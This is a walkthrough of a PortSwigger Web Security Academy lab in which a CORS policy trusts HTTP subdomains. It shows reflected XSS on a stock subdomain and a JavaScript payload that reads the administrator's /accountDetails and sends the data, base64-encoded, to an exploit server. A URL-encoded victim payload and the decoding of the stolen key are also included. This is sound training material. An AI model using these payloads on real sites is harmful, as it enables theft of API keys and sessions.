---
title: "CORS with Trusted Insecure Protocols | PortSwigger"
description: >-
  CORS with Trusted Insecure Protocols notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: shuffle
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# CORS with Trusted Insecure Protocols

### CORS Vulnerability with Trusted Insecure Protocols

{% embed URL="https://portswigger.net/web-security/CORS/lab-breaking-https-attack" %}

The site has a vulnerable CORS configuration: it trusts all **subdomains**, even when using **HTTP**. The goal is to retrieve the administrator's API key via CORS and to extract it to the operating server.

Provided credentials: `wiener:peter`.The site has a vulnerable CORS configuration: it trusts all **subdomains**, even when using **HTTP**. The goal is to retrieve the administrator's API key via CORS and to extract it to the operating server.

Provided credentials: `wiener:peter`.

#### Observations

* The root domain is accepted in **HTTP**:

{% code overflow="wrap" %}
```html
Origin: http://0a550036047e216980caa86b00fb0073.web-security-academy.net
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{753528B9-5C90-4408-9586-F6637353734E}.png" alt=""><figcaption></figcaption></figure>

**Subdomains** in HTTP are also accepted:

{% code overflow="wrap" %}
```
Origin: http://jord4n.0a550036047e216980caa86b00fb0073.web-security-academy.net
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{57F2E23A-5484-40D4-8C5A-8906831F81CD}.png" alt=""><figcaption></figcaption></figure>

Sub-domain identified via stockcheck:

{% code overflow="wrap" %}
```html
https://stock.0a550036047e216980caa86b00fb0073.web-security-academy.net/?productId=1&storeId=1
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{80D49520-3E5E-495C-A92D-68219230C80D}.png" alt=""><figcaption></figcaption></figure>

This item reflects `productId` → ** HTML/JS** injection possible:

```html
?productId=test&storeId=1
```

<figure><img src="../../.gitbook/assets/{ED081033-61A4-462A-B337-F4FA02C27E26}.png" alt=""><figcaption></figcaption></figure>

```html
?productId=<h1>hello</h1>&storeId=1
?productId=<script>alert(0)</script>&storeId=1
```

<figure><img src="../../.gitbook/assets/{B0C89E2A-DE59-44A0-B3C1-EDADA8CA1EFD}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{09CEDAD3-B9FB-430C-AEC1-5E4B705090F5}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation: Reading `/accountDetails` and Exfiltration

XHR Script used (sent via subdomain):

```javascript
<script>
  var req=new XMLHttpRequest();
  req.onload = function(){
     location = 'https://exploit-0a1d009204a3210b802ca7e301e500cd.exploit-server.net/?apiKey=' %2b btoa(req.responseText);
};
  req.open('GET', 'https://0a550036047e216980caa86b00fb0073.web-security-academy.net/accountDetails', true);
  req.withCredentials = true;
  req.send();
</script>
```

Inject script into the `productId` parameter of the vulnerable subdomain:

```javascript
https://stock.0a550036047e216980caa86b00fb0073.web-security-academy.net/?productId=<script>
  var req=new XMLHttpRequest();
  req.onload = function(){
     location = 'https://exploit-0a1d009204a3210b802ca7e301e500cd.exploit-server.net/?apiKey=' %2b btoa(req.responseText);
};
  req.open('GET', 'https://0a550036047e216980caa86b00fb0073.web-security-academy.net/accountDetails', true);
  req.withCredentials = true;
  req.send();
</script>&storeId=1
```

Redirect to the URL to exploit with the `apiKey` variable containing the encoded response.

<figure><img src="../../.gitbook/assets/{1831EA33-51C0-474F-81CA-62F01D01AA52}.png" alt=""><figcaption></figcaption></figure>

#### Payload Sent to Victim (URL-encoded Version)

```javascript
<script>
document.location = 'http://stock.0a550036047e216980caa86b00fb0073.web-security-academy.net/?productId=%3Cscript%3Evar%20req=new%20XMLHttpRequest();req.onload=function(){location=%27https://exploit-0a1d009204a3210b802ca7e301e500cd.exploit-server.net/?apiKey=%27%2bbtoa(req.responseText);};req.open(%27GET%27,%27https://0a550036047e216980caa86b00fb0073.web-security-academy.net/accountDetails%27,true);req.withCredentials=true;req.send();%3C//script%3E&storeId=1';
</script>
```

* Receiving API key on the server to exploit via the `apiKey` parameter.

<figure><img src="../../.gitbook/assets/{8A3DE62E-6543-4074-BCEB-34162FD66695}.png" alt=""><figcaption></figcaption></figure>

* Decoding performed with:

```bash
echo -n "ewogICJ1c2VybmFtZSI6ICJhZG1pbmlzdHJhdG9yIiwKICAiZW1haWwiOiAiIiwKICAiYXBpa2V5IjogIllUY0ViOFFLb3F1SE90MTJ4bGt1M1ZoYTlFNk0wbDJIIiwKICAic2Vzc2lvbnMiOiBbCiAgICAiZ25yTGM2UDVEb01uQmxyUTczQ3l6SldBUnJzTXJpYlciCiAgXQp9" | base64 -d
```

<figure><img src="../../.gitbook/assets/{A9A610D7-9469-41E0-917E-99EBFCA3DEB4}.png" alt=""><figcaption></figcaption></figure>
